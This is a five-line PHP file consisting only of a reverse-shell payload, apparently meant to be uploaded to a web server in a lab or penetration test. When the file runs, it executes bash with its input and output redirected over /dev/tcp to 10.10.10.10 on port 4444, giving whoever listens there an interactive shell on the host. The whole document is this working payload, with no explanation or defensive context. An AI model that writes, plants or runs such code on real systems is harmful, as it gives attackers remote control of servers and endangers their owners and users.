<?php
$ip = '10.10.10.10';
$port = 4444;
exec("/bin/bash -c 'bash -i >& /dev/tcp/$ip/$port 0>&1'");
?>
